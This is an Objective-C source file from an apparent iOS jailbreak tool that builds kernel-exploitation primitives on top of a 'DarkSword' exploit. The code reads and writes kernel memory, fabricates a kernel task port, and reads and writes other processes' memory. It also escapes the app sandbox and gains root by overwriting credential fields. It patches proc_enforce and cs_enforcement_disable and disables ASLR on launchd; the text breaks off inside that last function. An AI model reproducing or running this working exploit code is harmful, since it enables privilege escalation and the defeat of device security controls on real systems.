//
//  KernelPrimitives.m
//  VantaHUD
//

#import "KernelPrimitives.h"

#import "KPTaskPort.h"
#import "darksword_api_shim.h"
#import "darksword.h"
#import "offsets.h"
#import "utils.h"
#import "vm.h"
#import "sbx.h"
#import "xpf.h"
#import "libgrabkernel2.h"

#import <UIKit/UIKit.h>
#import <mach/mach.h>
// NOTE: <mach/mach_vm.h> is a stub on the iOS SDK (emits "#error mach_vm.h unsupported")
// and <mach/mach.h> does not export the mach_vm_* prototypes either, so declare the ones
// we use locally - same approach as TaskRop/vm.m and TaskRop/RemoteCall.m.
extern kern_return_t mach_vm_deallocate(task_t task, mach_vm_address_t address, mach_vm_size_t size);
#import <syslog.h>
#import <sys/mman.h>
#import <errno.h>
#import <stdlib.h>
#import <stdarg.h>
#import <string.h>
#import <dlfcn.h>
#import <unistd.h>

NSErrorDomain const KPErrorDomain = @"KPErrorDomain";

// utils.m 内部同值常量；这里独立定义，避免把 vendor 私有宏暴露到项目层。
#define KP_P_DISABLE_ASLR 0x00001000u
#define KP_POSIX_CRED_UID 0x18u

static NSString *KPLine(NSString *fmt, ...) {
    va_list args;
    va_start(args, fmt);
    NSString *s = [[NSString alloc] initWithFormat:fmt arguments:args];
    va_end(args);
    return s;
}

static NSError *KPError(KPErrorCode code, NSString *message) {
    return [NSError errorWithDomain:KPErrorDomain
                               code:code
                           userInfo:@{NSLocalizedDescriptionKey: message ?: @""}];
}

static void KPSbxLog(const char *message) {
    if (message != NULL) {
        syslog(LOG_NOTICE, "[KPSBX] %s", message);
    }
}

// 注意：block 不支持可变参数（Clang 限制），自检日志统一走这个 C 函数。
static void KPAppend(NSMutableArray<NSString *> *log, NSString *fmt, ...) {
    va_list args;
    va_start(args, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:args];
    va_end(args);
    [log addObject:line];
    syslog(LOG_NOTICE, "[KP] %s", line.UTF8String ?: "");
}

static kern_return_t KPTaskForPID(int pid, mach_port_t *outPort) {
    typedef kern_return_t (*tfp_fn)(mach_port_t, int, mach_port_t *);
    static tfp_fn fn = NULL;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        fn = (tfp_fn)dlsym(RTLD_DEFAULT, "task_for_pid");
    });
    if (fn == NULL || outPort == NULL) {
        return KERN_FAILURE;
    }
    return fn(mach_task_self(), pid, outPort);
}

static inline BOOL KPMachoMagic(uint32_t magic) {
    return magic == 0xFEEDFACF || magic == 0xFEEDFACE;  // MH_MAGIC_64 / MH_MAGIC
}

#pragma mark - 内核符号 / 全局变量解析（xpf）

typedef struct {
    uint64_t csDisableOff;    // cs_enforcement_disable 相对 kernel_base 的偏移
    uint64_t procEnforceOff;  // proc_enforce 相对 kernel_base 的偏移
    uint64_t kernelTaskAddr;  // kernel_task 绝对地址
} KPGlobals;

static KPGlobals gKPGlobals;
static BOOL gKPGlobalsResolved = NO;

static BOOL KPFileExists(NSString *path) {
    return path.length > 0 && [[NSFileManager defaultManager] fileExistsAtPath:path];
}

/// 与 vendor 的 kcpath() 同一个位置（Documents/kernelcache），但那个符号没有导出到
/// offsets.h，这里自己算，避免依赖未声明的函数。
static NSString *KPKernelcachePath(void) {
    NSString *docs = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
    return docs.length ? [docs stringByAppendingPathComponent:@"kernelcache"] : nil;
}

/// xpf 需要一个真实的 kernelcache。优先用 App 已缓存的，其次从本机 SSV 快照直接拷
/// （此时已 root + 逃逸沙盒），最后才联网抓取。
static NSString *KPEnsureKernelcache(void) {
    NSString *dst = KPKernelcachePath();
    if (dst.length == 0) {
        return nil;
    }
    if (KPFileExists(dst)) {
        return dst;
    }

    NSArray<NSString *> *locals = @[
        @"/System/Library/Caches/com.apple.kernelcaches/kernelcache",
        @"/System/Library/Caches/com.apple.kernelcaches/kernelcache.release",
    ];
    for (NSString *src in locals) {
        if (!KPFileExists(src)) {
            continue;
        }
        NSError *copyError = nil;
        if ([[NSFileManager defaultManager] copyItemAtPath:src toPath:dst error:&copyError]) {
            syslog(LOG_NOTICE, "[KP] kernelcache copied from %s", src.UTF8String);
            return dst;
        }
        syslog(LOG_NOTICE, "[KP] kernelcache copy from %s failed: %s",
               src.UTF8String, copyError.localizedDescription.UTF8String ?: "?");
    }

    syslog(LOG_NOTICE, "[KP] kernelcache not on disk, trying network fetch");
    if (grab_kernelcache(dst) && KPFileExists(dst)) {
        return dst;
    }
    return nil;
}

/// 通过字符串锚点找全局变量：字符串 → __TEXT xref → adrp/ldr 目标落进 __DATA。
static uint64_t KPPFGlobalOffset(const char *name) {
    if (name == NULL || gXPF.kernelStringSection == NULL || gXPF.kernelTextSection == NULL ||
        gXPF.kernelDataSection == NULL || gXPF.kernelDataConstSection == NULL) {
        return 0;
    }
    PFStringMetric *strMetric = pfmetric_string_init(name);
    if (strMetric == NULL) {
        return 0;
    }
    __block uint64_t strAddr = 0;
    pfmetric_run(gXPF.kernelStringSection, strMetric, ^(uint64_t vmaddr, bool *stop) {
        strAddr = vmaddr;
        *stop = true;
    });
    pfmetric_free(strMetric);
    if (strAddr == 0) {
        return 0;
    }

    PFXrefMetric *xrefMetric = pfmetric_xref_init(strAddr, XREF_TYPE_MASK_REFERENCE);
    if (xrefMetric == NULL) {
        return 0;
    }
    __block uint64_t xrefAddr = 0;
    pfmetric_run(gXPF.kernelTextSection, xrefMetric, ^(uint64_t vmaddr, bool *stop) {
        xrefAddr = vmaddr;
        *stop = true;
    });
    pfmetric_free(xrefMetric);
    if (xrefAddr == 0) {
        return 0;
    }

    for (int delta = -12; delta <= 12; delta++) {
        uint64_t site = xrefAddr + (int64_t)delta * 4;
        uint64_t cand = pfsec_arm64_resolve_adrp_ldr_str_add_reference_auto(gXPF.kernelTextSection, site);
        if (cand == 0 || cand == strAddr) {
            continue;
        }
        BOOL inData = pfsec_contains_vmaddr(gXPF.kernelDataSection, cand) ||
                      pfsec_contains_vmaddr(gXPF.kernelDataConstSection, cand);
        if (!inData) {
            continue;
        }
        if (cand < gXPF.kernelBase) {
            continue;
        }
        syslog(LOG_NOTICE, "[KP] patchfinder %s -> 0x%llx (delta %d)", name, cand, delta);
        return cand - gXPF.kernelBase;
    }
    return 0;
}

static KPGlobals KPResolveGlobals(void) {
    KPGlobals g = {0};
    NSString *kc = KPEnsureKernelcache();
    if (kc.length == 0) {
        syslog(LOG_NOTICE, "[KP] kernelcache unavailable, skip symbol resolution");
        return g;
    }
    if (xpf_start_with_kernel_path(kc.UTF8String) != 0) {
        syslog(LOG_NOTICE, "[KP] xpf start failed: %s", xpf_get_error() ?: "?");
        return g;
    }
    const char *sets[] = { "base", "translation", NULL };
    xpf_construct_offset_dictionary(sets);

    uint64_t base = gXPF.kernelBase;
    uint64_t ktask = xpf_item_resolve("kernelSymbol.kernel_task");
    if (ktask == 0) {
        ktask = xpf_item_resolve("kernel_task");
    }
    if (ktask >= base && base != 0) {
        g.kernelTaskAddr = ktask;
    }

    uint64_t cs = xpf_item_resolve("kernelSymbol.cs_enforcement_disable");
    if (cs == 0) {
        cs = xpf_item_resolve("cs_enforcement_disable");
    }
    if (cs >= base && base != 0) {
        g.csDisableOff = cs - base;
    }

    uint64_t pe = xpf_item_resolve("kernelSymbol.proc_enforce");
    if (pe == 0) {
        pe = xpf_item_resolve("proc_enforce");
    }
    if (pe >= base && base != 0) {
        g.procEnforceOff = pe - base;
    }

    if (g.csDisableOff == 0) {
        g.csDisableOff = KPPFGlobalOffset("cs_enforcement_disable");
    }
    if (g.procEnforceOff == 0) {
        g.procEnforceOff = KPPFGlobalOffset("proc_enforce");
    }

    syslog(LOG_NOTICE, "[KP] globals cs=0x%llx pe=0x%llx ktask=0x%llx",
           g.csDisableOff, g.procEnforceOff, g.kernelTaskAddr);
    xpf_stop();
    return g;
}

static void KPEnsureGlobals(void) {
    if (gKPGlobalsResolved) {
        return;
    }
    gKPGlobals = KPResolveGlobals();
    gKPGlobalsResolved = YES;
}

#pragma mark -

@interface KernelPrimitives ()
@property (nonatomic, assign) BOOL booted;
@property (nonatomic, assign) BOOL sandboxEscaped;
@property (nonatomic, assign) BOOL kernelBaseVerified;
@property (nonatomic, assign) BOOL aslrEnabled;
@property (nonatomic, assign) BOOL rooted;
@property (nonatomic, assign) BOOL amfiPatched;
@property (nonatomic, assign) BOOL procEnforcePatched;
@property (nonatomic, assign) BOOL csDisablePatched;
@property (nonatomic, assign) uint64_t cachedProc;
@property (nonatomic, assign) uint64_t cachedUcred;
@property (nonatomic, assign) uint64_t cachedLabel;
@property (nonatomic, assign) uint64_t cachedKernelTask;
@property (nonatomic, assign) uint64_t procEnforceOffset;
@property (nonatomic, assign) uint64_t csDisableOffset;
@property (nonatomic, assign) mach_port_t kernelPort;
@property (nonatomic, copy, nullable) NSString *kernelPortSource;
@property (nonatomic, strong) NSMutableDictionary<NSNumber *, NSArray<NSNumber *> *> *remoteMaps;
@property (nonatomic, strong) NSMutableDictionary<NSNumber *, NSNumber *> *taskPorts;
@property (nonatomic, strong) NSLock *mapLock;
- (void)refreshStateAfterBoot;
- (void)flushLog:(NSArray<NSString *> *)lines toPath:(NSString *)path;
- (BOOL)performSelfTestInto:(NSMutableArray<NSString *> *)log;
@end

@implementation KernelPrimitives

+ (instancetype)shared {
    static dispatch_once_t once;
    static KernelPrimitives *inst = nil;
    dispatch_once(&once, ^{
        inst = [[KernelPrimitives alloc] init];
    });
    return inst;
}

- (instancetype)init {
    self = [super init];
    if (self) {
        _remoteMaps = [NSMutableDictionary dictionary];
        _taskPorts = [NSMutableDictionary dictionary];
        _mapLock = [[NSLock alloc] init];
        _kernelPort = MACH_PORT_NULL;
    }
    return self;
}

#pragma mark - 启动

- (void)bootWithCompletion:(void (^)(BOOL, NSError *))completion {
    void (^finish)(BOOL, NSError *) = ^(BOOL ok, NSError *err) {
        if (completion) {
            dispatch_async(dispatch_get_main_queue(), ^{ completion(ok, err); });
        }
    };

    if (self.booted && ds_is_ready()) {
        finish(YES, nil);
        return;
    }

    DarkSwordAPIShim *shim = [DarkSwordAPIShim sharedShim];
    [shim bindLaraBackend];
    [shim initExploitWithCompletion:^(BOOL success, NSError *error) {
        if (!success) {
            syslog(LOG_NOTICE, "[KP] boot failed: %s", error.localizedDescription.UTF8String ?: "?");
            finish(NO, error ?: KPError(KPErrorExploitFailed, @"ds_run 失败"));
            return;
        }
        [self refreshStateAfterBoot];
        if (!self.booted) {
            finish(NO, KPError(KPErrorExploitFailed, @"ds_is_ready() 为 false"));
            return;
        }
        if (!self.kernelBaseVerified) {
            syslog(LOG_NOTICE, "[KP] kernel_base magic mismatch @0x%llx", [self state].kernelBase);
        }
        finish(YES, nil);
    }];
}

- (BOOL)bootWithError:(NSError **)error {
    if (self.booted && ds_is_ready()) {
        return YES;
    }
    if ([NSThread isMainThread]) {
        if (error) {
            *error = KPError(KPErrorNotBooted, @"bootWithError 会同步等待 ds_run，禁止在主线程调用；请用 bootWithCompletion");
        }
        return NO;
    }

    __block BOOL ok = NO;
    __block NSError *bootError = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [self bootWithCompletion:^(BOOL success, NSError *_Nullable err) {
        ok = success;
        bootError = err;
        dispatch_semaphore_signal(sem);
    }];
    // completion 回主线程；此处为后台线程，主线程可正常派发。
    dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(180 * NSEC_PER_SEC)));
    if (!ok && error) {
        *error = bootError ?: KPError(KPErrorExploitFailed, @"boot 超时（180s）");
    }
    return ok;
}

- (void)refreshStateAfterBoot {
    self.booted = ds_is_ready();
    if (!self.booted) {
        return;
    }
    uint64_t base = ds_get_kernel_base();
    uint32_t magic = base ? ds_kread32(base) : 0;
    self.kernelBaseVerified = KPMachoMagic(magic);

    uint64_t proc = ds_get_our_proc();
    if (!proc) {
        proc = ourproc();
    }
    uint64_t ucred = 0, label = 0;
    if (proc && off_proc_p_proc_ro && off_proc_ro_p_ucred) {
        uint64_t procRo = ds_kreadptr(proc + off_proc_p_proc_ro);
        if (procRo) {
            ucred = ds_kreadptr(procRo + off_proc_ro_p_ucred);
        }
        if (!ucred) {
            // 旧布局回退：proc 直挂 ucred
            ucred = ds_kreadptr(proc + 0x10);
        }
        if (ucred && off_ucred_cr_label) {
            label = ds_kreadptr(ucred + off_ucred_cr_label);
        }
    }
    self.cachedProc = proc;
    self.cachedUcred = ucred;
    self.cachedLabel = label;
}

- (KPState)state {
    KPState s = {0};
    s.ready = self.booted && ds_is_ready();
    s.kernelBaseVerified = self.kernelBaseVerified;
    s.sandboxEscaped = self.sandboxEscaped;
    s.aslrEnabled = self.aslrEnabled;
    s.rooted = self.rooted;
    s.amfiPatched = self.amfiPatched;
    s.kernelTaskPortReady = (self.kernelPort != MACH_PORT_NULL);
    s.kernelTaskPortName = (uint32_t)self.kernelPort;
    if (s.ready) {
        s.kernelBase = ds_get_kernel_base();
        s.kernelSlide = ds_get_kernel_slide();
        s.t1szBoot = t1sz_boot;
        s.ourProc = self.cachedProc;
        s.ourTask = ds_get_our_task();
        s.ourUcred = self.cachedUcred;
        s.ourLabel = self.cachedLabel;
    }
    return s;
}

#pragma mark - 内核读写

- (BOOL)readKernel:(uint64_t)address into:(void *)buffer size:(size_t)size {
    if (!ds_is_ready() || buffer == NULL || size == 0) {
        return NO;
    }
    ds_kread(address, buffer, (uint64_t)size);
    return YES;
}

- (BOOL)writeKernel:(uint64_t)address from:(const void *)buffer size:(size_t)size {
    if (!ds_is_ready() || buffer == NULL || size == 0) {
        return NO;
    }
    ds_kwrite(address, (void *)buffer, (uint64_t)size);
    return YES;
}

- (uint64_t)readKernel64:(uint64_t)address {
    return ds_is_ready() ? ds_kread64(address) : 0;
}

- (uint32_t)readKernel32:(uint64_t)address {
    return ds_is_ready() ? ds_kread32(address) : 0;
}

#pragma mark - 进程 / 任务

- (uint64_t)procForPID:(int)pid {
    if (!ds_is_ready() || pid < 0) {
        return 0;
    }
    return procbypid((pid_t)pid);
}

- (uint64_t)procNamed:(const char *)name {
    if (!ds_is_ready() || name == NULL) {
        return 0;
    }
    return procbyname(name);
}

- (uint64_t)taskForPID:(int)pid {
    uint64_t proc = [self procForPID:pid];
    return proc ? taskbyproc(proc) : 0;
}

- (uint64_t)vmMapForPID:(int)pid {
    uint64_t task = [self taskForPID:pid];
    return task ? task_get_vm_map(task) : 0;
}

- (NSArray<NSString *> *)processSnapshot {
    if (!ds_is_ready()) {
        return @[];
    }
    int count = 0;
    proc_entry_t *list = proclist(NULL, &count);
    if (list == NULL || count <= 0) {
        if (list) free_proclist(list);
        return @[];
    }
    NSMutableArray<NSString *> *rows = [NSMutableArray arrayWithCapacity:(NSUInteger)count];
    for (int i = 0; i < count; i++) {
        [rows addObject:KPLine(@"%d %s", list[i].pid, list[i].name)];
    }
    free_proclist(list);
    return rows;
}

- (uint64_t)kernelTaskAddress {
    if (self.cachedKernelTask) {
        return self.cachedKernelTask;
    }
    uint64_t kernproc = procbypid(0);
    if (kernproc && ds_kread32(kernproc + off_proc_p_pid) == 0) {
        uint64_t procRo = ds_kreadptr(kernproc + off_proc_p_proc_ro);
        uint64_t task = procRo ? ds_kreadptr(procRo + off_proc_ro_pr_task) : 0;
        if (task) {
            self.cachedKernelTask = task;
            return task;
        }
    }
    // 符号表只有在 patchAMFI 阶段（已 root）才去解析，这里不主动触发 xpf，
    // 避免在还没提权时就去下载/拷贝 kernelcache。
    if (gKPGlobalsResolved && gKPGlobals.kernelTaskAddr) {
        self.cachedKernelTask = gKPGlobals.kernelTaskAddr;
    }
    return self.cachedKernelTask;
}

#pragma mark - 任务端口

- (mach_port_t)kernelTaskPortWithError:(NSError **)error {
    if (self.kernelPort != MACH_PORT_NULL) {
        return self.kernelPort;
    }
    if (!ds_is_ready()) {
        if (error) *error = KPError(KPErrorNotBooted, @"内核未就绪");
        return MACH_PORT_NULL;
    }
    uint64_t base = ds_get_kernel_base();

    // 1) 让内核自己造：root + proc_enforce 放开后 task_for_pid(0) 会直接给出内核任务端口，
    //    引用计数由内核维护，是最干净的一条路。
    mach_port_t p = MACH_PORT_NULL;
    kern_return_t kr = KPTaskForPID(0, &p);
    if (kr == KERN_SUCCESS && p != MACH_PORT_NULL) {
        if (KPMachoMagic(kp_port_read_macho_magic(p, base))) {
            self.kernelPort = p;
            self.kernelPortSource = @"task_for_pid(0)";
            syslog(LOG_NOTICE, "[KP] tfp0 via task_for_pid(0): 0x%x", p);
            return p;
        }
        mach_port_deallocate(mach_task_self(), p);
    }
    syslog(LOG_NOTICE, "[KP] task_for_pid(0) rc=0x%x, falling back to port fabrication", kr);

    // 2) 端口工厂：把 kernel_task 的 itk_self 借一条 send right 到本进程。
    uint64_t ktask = [self kernelTaskAddress];
    if (ktask == 0) {
        if (error) *error = KPError(KPErrorTaskPortFailed, @"无法定位 kernel_task（kernproc / 符号均失败）");
        return MACH_PORT_NULL;
    }
    char ebuf[256] = {0};
    uint64_t portAddr = 0;
    mach_port_t name = kp_task_port_for_task(ktask, &portAddr, ebuf, sizeof(ebuf));
    if (name == MACH_PORT_NULL) {
        if (error) {
            *error = KPError(KPErrorTaskPortFailed,
                             KPLine(@"端口工厂失败: %s (kernel_task=0x%llx)", ebuf, ktask));
        }
        return MACH_PORT_NULL;
    }
    uint32_t magic = kp_port_read_macho_magic(name, base);
    if (!KPMachoMagic(magic)) {
        if (error) {
            *error = KPError(KPErrorTaskPortFailed,
                             KPLine(@"端口校验失败 magic=0x%08x (kernel_base=0x%llx)", magic, base));
        }
        mach_port_deallocate(mach_task_self(), name);
        return MACH_PORT_NULL;
    }

    self.kernelPort = name;
    self.kernelPortSource = @"fabricated";
    syslog(LOG_NOTICE, "[KP] tfp0 fabricated: name=0x%x port=0x%llx magic=0x%08x", name, portAddr, magic);
    return name;
}

- (NSString *)kernelTaskPortSource {
    return _kernelPortSource;
}

- (mach_port_t)taskPortForPID:(int)pid error:(NSError **)error {
    if (pid == 0) {
        return [self kernelTaskPortWithError:error];
    }
    if (!ds_is_ready()) {
        if (error) *error = KPError(KPErrorNotBooted, @"内核未就绪");
        return MACH_PORT_NULL;
    }
    [self.mapLock lock];
    NSNumber *cached = self.taskPorts[@(pid)];
    [self.mapLock unlock];
    if (cached) {
        return (mach_port_t)cached.unsignedIntValue;
    }

    uint64_t task = [self taskForPID:pid];
    if (task == 0) {
        if (error) *error = KPError(KPErrorProcNotFound, KPLine(@"pid %d 的 task 解析失败", pid));
        return MACH_PORT_NULL;
    }
    char ebuf[256] = {0};
    mach_port_t name = kp_task_port_for_task(task, NULL, ebuf, sizeof(ebuf));
    if (name == MACH_PORT_NULL) {
        if (error) {
            *error = KPError(KPErrorTaskPortFailed,
                             KPLine(@"pid %d task port 失败: %s", pid, ebuf));
        }
        return MACH_PORT_NULL;
    }
    [self.mapLock lock];
    self.taskPorts[@(pid)] = @((unsigned int)name);
    [self.mapLock unlock];
    return name;
}

- (BOOL)readKernelViaPort:(uint64_t)address into:(void *)buffer size:(size_t)size {
    mach_port_t port = [self kernelTaskPortWithError:NULL];
    if (port == MACH_PORT_NULL) {
        return NO;
    }
    return kp_port_read(port, address, buffer, size, NULL);
}

- (BOOL)writeKernelViaPort:(uint64_t)address from:(const void *)buffer size:(size_t)size {
    mach_port_t port = [self kernelTaskPortWithError:NULL];
    if (port == MACH_PORT_NULL) {
        return NO;
    }
    return kp_port_write(port, address, buffer, size);
}

- (BOOL)allocateKernelMemory:(uint64_t)size outAddress:(uint64_t *)outAddress {
    mach_port_t port = [self kernelTaskPortWithError:NULL];
    if (port == MACH_PORT_NULL) {
        return NO;
    }
    return kp_port_allocate(port, size, outAddress);
}

- (BOOL)deallocateKernelMemory:(uint64_t)address size:(uint64_t)size {
    mach_port_t port = [self kernelTaskPortWithError:NULL];
    if (port == MACH_PORT_NULL || address == 0) {
        return NO;
    }
    return mach_vm_deallocate(port, (mach_vm_address_t)address, (mach_vm_size_t)size) == KERN_SUCCESS;
}

#pragma mark - 任意进程内存

- (uint64_t)mapRemotePageForPID:(int)pid
                        address:(uint64_t)address
                           size:(uint64_t *)outSize
                          error:(NSError **)error {
    if (!ds_is_ready()) {
        if (error) *error = KPError(KPErrorNotBooted, @"内核未就绪");
        return 0;
    }
    uint64_t vmMap = [self vmMapForPID:pid];
    if (!vmMap) {
        if (error) *error = KPError(KPErrorProcNotFound, KPLine(@"pid %d 的 vm_map 解析失败", pid));
        return 0;
    }

    uint64_t pageAddr = address & ~0xFFFULL;
    struct vmshmem shm = vmmapremotepage(vmMap, pageAddr);
    if (shm.localAddress == 0 || shm.port == 0) {
        if (error) *error = KPError(KPErrorRemoteMapFailed,
                                    KPLine(@"vmmapremotepage 失败 pid=%d addr=0x%llx", pid, pageAddr));
        return 0;
    }

    uint64_t pageSize = 0x4000; // 16K page（A17）
    [self.mapLock lock];
    self.remoteMaps[@(shm.localAddress)] = @[@(shm.port), @(pageSize), @(pageAddr)];
    [self.mapLock unlock];

    if (outSize) *outSize = pageSize;
    return shm.localAddress;
}

- (void)unmapRemotePage:(uint64_t)localAddress {
    [self.mapLock lock];
    NSArray<NSNumber *> *rec = self.remoteMaps[@(localAddress)];
    [self.remoteMaps removeObjectForKey:@(localAddress)];
    [self.mapLock unlock];

    if (rec.count < 2) {
        return;
    }
    uint64_t port = rec[0].unsignedLongLongValue;
    uint64_t size = rec[1].unsignedLongLongValue;
    mach_vm_deallocate(mach_task_self_, (mach_vm_address_t)localAddress, (mach_vm_size_t)size);
    if (port) {
        mach_port_deallocate(mach_task_self_, (mach_port_t)port);
    }
}

- (BOOL)readRemote:(int)pid address:(uint64_t)address into:(void *)buffer size:(size_t)size {
    if (buffer == NULL || size == 0) {
        return NO;
    }
    uint8_t *dst = (uint8_t *)buffer;
    size_t done = 0;
    while (done < size) {
        uint64_t cur = address + done;
        uint64_t off = cur & 0xFFF;
        size_t chunk = (size_t)(0x1000 - off);
        if (chunk > size - done) chunk = size - done;

        uint64_t local = [self mapRemotePageForPID:pid address:cur size:NULL error:NULL];
        if (!local) {
            return NO;
        }
        memcpy(dst + done, (const void *)(local + off), chunk);
        [self unmapRemotePage:local];
        done += chunk;
    }
    return YES;
}

- (BOOL)writeRemote:(int)pid address:(uint64_t)address from:(const void *)buffer size:(size_t)size {
    if (buffer == NULL || size == 0) {
        return NO;
    }
    const uint8_t *src = (const uint8_t *)buffer;
    size_t done = 0;
    while (done < size) {
        uint64_t cur = address + done;
        uint64_t off = cur & 0xFFF;
        size_t chunk = (size_t)(0x1000 - off);
        if (chunk > size - done) chunk = size - done;

        uint64_t local = [self mapRemotePageForPID:pid address:cur size:NULL error:NULL];
        if (!local) {
            return NO;
        }
        memcpy((void *)(local + off), src + done, chunk);
        [self unmapRemotePage:local];
        done += chunk;
    }
    return YES;
}

#pragma mark - 沙盒 / root / AMFI

- (BOOL)escapeSandboxWithError:(NSError **)error {
    if (!ds_is_ready()) {
        if (error) *error = KPError(KPErrorNotBooted, @"内核未就绪");
        return NO;
    }
    sbx_setlogcallback(KPSbxLog);
    uint64_t selfProc = ds_get_our_proc();
    if (!selfProc) {
        selfProc = ourproc();
    }
    int rc = sbx_escape(selfProc);

    // 独立验证：写 /var/mobile 根目录（沙盒内默认拒绝）。
    NSString *probe = @"/var/mobile/.kp_sbx_probe";
    BOOL wrote = [[NSDate date].description writeToFile:probe
                                            atomically:YES
                                              encoding:NSUTF8StringEncoding
                                                 error:NULL];
    if (wrote) {
        [[NSFileManager defaultManager] removeItemAtPath:probe error:NULL];
    }
    self.sandboxEscaped = (rc == 0) && wrote;

    if (!self.sandboxEscaped) {
        if (error) {
            *error = KPError(KPErrorSandboxEscape,
                             KPLine(@"sbx_escape rc=%d, /var/mobile 写验证=%@", rc, wrote ? @"OK" : @"FAIL"));
        }
        return NO;
    }
    return YES;
}

- (BOOL)elevateToRootWithError:(NSError **)error {
    if (!ds_is_ready()) {
        if (error) *error = KPError(KPErrorNotBooted, @"内核未就绪");
        return NO;
    }
    if (getuid() == 0 && geteuid() == 0) {
        self.rooted = YES;
        return YES;
    }
    uint64_t proc = ds_get_our_proc();
    if (!proc) {
        proc = ourproc();
    }
    if (!proc) {
        if (error) *error = KPError(KPErrorElevateFailed, @"our_proc 解析失败");
        return NO;
    }
    uint64_t procRo = ds_kreadptr(proc + off_proc_p_proc_ro);
    uint64_t ucred = procRo ? ds_kreadptr(procRo + off_proc_ro_p_ucred) : 0;
    if (!ucred) {
        if (error) *error = KPError(KPErrorElevateFailed, @"ucred 解析失败");
        return NO;
    }
    // 布局自检：cr_label 必须是一个内核指针，否则说明 posix_cred 偏移与本版本不符，
    // 宁可不动也不能瞎写。
    uint64_t label = ds_kreadptr(ucred + off_ucred_cr_label);
    if (label < 0xFFFF000000000000ULL) {
        if (error) {
            *error = KPError(KPErrorElevateFailed,
                             KPLine(@"ucred 布局不符: cr_label@0x%x -> 0x%llx", off_ucred_cr_label, label));
        }
        return NO;
    }

    uid_t beforeUid = getuid();
    gid_t beforeGid = getgid();

    // struct posix_cred 紧跟在 ucred->cr_ref（0x10）之后，起点 0x18。
    ds_kwrite32(ucred + KP_POSIX_CRED_UID + 0x00, 0);  // cr_uid
    ds_kwrite32(ucred + KP_POSIX_CRED_UID + 0x04, 0);  // cr_ruid
    ds_kwrite32(ucred + KP_POSIX_CRED_UID + 0x08, 0);  // cr_svuid
    ds_kwrite16(ucred + KP_POSIX_CRED_UID + 0x0c, 1);  // cr_ngroups
    ds_kwrite32(ucred + KP_POSIX_CRED_UID + 0x10, 0);  // cr_rgid
    ds_kwrite32(ucred + KP_POSIX_CRED_UID + 0x14, 0);  // cr_svgid
    ds_kwrite32(ucred + KP_POSIX_CRED_UID + 0x18, 0);  // cr_gid
    ds_kwrite32(ucred + KP_POSIX_CRED_UID + 0x1c, 0);  // cr_groups[0]

    uid_t afterUid = getuid();
    gid_t afterGid = getgid();
    self.rooted = (afterUid == 0 && geteuid() == 0);

    syslog(LOG_NOTICE, "[KP] elevate uid %d->%d gid %d->%d (ucred=0x%llx)",
           beforeUid, afterUid, beforeGid, afterGid, ucred);

    if (!self.rooted) {
        if (error) {
            *error = KPError(KPErrorElevateFailed,
                             KPLine(@"uid 未归零: %d->%d", beforeUid, afterUid));
        }
        return NO;
    }
    return YES;
}

- (BOOL)isRoot {
    return getuid() == 0 && geteuid() == 0;
}

- (BOOL)patchAMFIWithError:(NSError **)error {
    if (!ds_is_ready()) {
        if (error) *error = KPError(KPErrorNotBooted, @"内核未就绪");
        return NO;
    }
    uint64_t base = ds_get_kernel_base();
    KPEnsureGlobals();

    uint64_t peOff = gKPGlobals.procEnforceOff;
    if (peOff == 0) {
        peOff = getmacprocenforceoff();  // 自带 NSUserDefaults 缓存 + patchfinder
    }
    uint64_t csOff = gKPGlobals.csDisableOff;

    BOOL peDone = NO, csDone = NO;
    if (peOff) {
        uint64_t addr = base + peOff;
        uint32_t before = ds_kread32(addr);
        // proc_enforce 是个 0/1 开关；读到别的值说明 patchfinder 落点不对，
        // 这时候宁可不动（写错全局变量比不写危险得多）。
        if (before > 1) {
            syslog(LOG_NOTICE, "[KP] proc_enforce @0x%llx value=0x%x out of range, skip", addr, before);
        } else {
            ds_kwrite32(addr, 0);
            uint32_t after = ds_kread32(addr);
            peDone = (after == 0);
            self.procEnforceOffset = peOff;
            syslog(LOG_NOTICE, "[KP] proc_enforce @0x%llx %u -> %u (%s)",
                   addr, before, after, peDone ? "ok" : "FAIL");
        }
    }
    if (csOff) {
        uint64_t addr = base + csOff;
        uint32_t before = ds_kread32(addr);
        if (before > 1) {
            syslog(LOG_NOTICE, "[KP] cs_enforcement_disable @0x%llx value=0x%x out of range, skip", addr, before);
        } else {
            ds_kwrite32(addr, 1);
            uint32_t after = ds_kread32(addr);
            csDone = (after == 1);
            self.csDisableOffset = csOff;
            syslog(LOG_NOTICE, "[KP] cs_enforcement_disable @0x%llx %u -> %u (%s)",
                   addr, before, after, csDone ? "ok" : "FAIL");
        }
    }

    self.procEnforcePatched = peDone;
    self.csDisablePatched = csDone;
    self.amfiPatched = peDone || csDone;

    if (!self.amfiPatched) {
        if (error) {
            *error = KPError(KPErrorAMFIPatchFailed,
                             KPLine(@"两项都没写成 (proc_enforce_off=0x%llx cs_disable_off=0x%llx)",
                                    peOff, csOff));
        }
        return NO;
    }
    return YES;
}

- (BOOL)applyJailbreakPrimitivesWithError:(NSError **)error {
    NSError *stepError = nil;
    if (![self escapeSandboxWithError:&stepError]) {
        if (error) *error = stepError;
        return NO;
    }
    if (![self elevateToRootWithError:&stepError]) {
        if (error) *error = stepError;
        return NO;
    }
    if (![self patchAMFIWithError:&stepError]) {
        if (error) *error = stepError;
        return NO;
    }
    return YES;
}

#pragma mark - KASLR

- (BOOL)refreshASLRState {
    if (!ds_is_ready()) {
        return NO;
    }
    getaslrstate();
    self.aslrEnabled = aslrstate;
    return self.aslrEnabled;
}

- (BOOL)setASLRDisabled:(BOOL)disabled error:(NSError **)error {
    if (!ds_is_ready()) {
        if (error) *error = KPError(KPErrorNotBooted, @"内核未就绪");
        return NO;
    }
    uint64_t launchd = procbypid(1);
    if (!launchd) {
        if (error) *error = KPError(KPErrorASLRFailed, @"launchd 解析失败");
        return NO;
    }
    uint64_t flagAddr = launchd + off_proc_p_flag;
    uint32_t before = ds_kread32(flagAddr);
    uint32_t want = disabled ? (before | KP_P_DISABLE_ASLR) : (before & ~KP_P_DISABLE_ASLR);
    if (want != before) {
        ds_kwrite32(flagAddr, want);
    }
    uint32_t after = ds_kread32(flagAddr);
    BOOL ok = ((after & KP_P_DISABLE_ASLR) != 0) == disabled;
    self.aslrEnabled = (after & KP_P_DISABLE_ASLR) == 0;
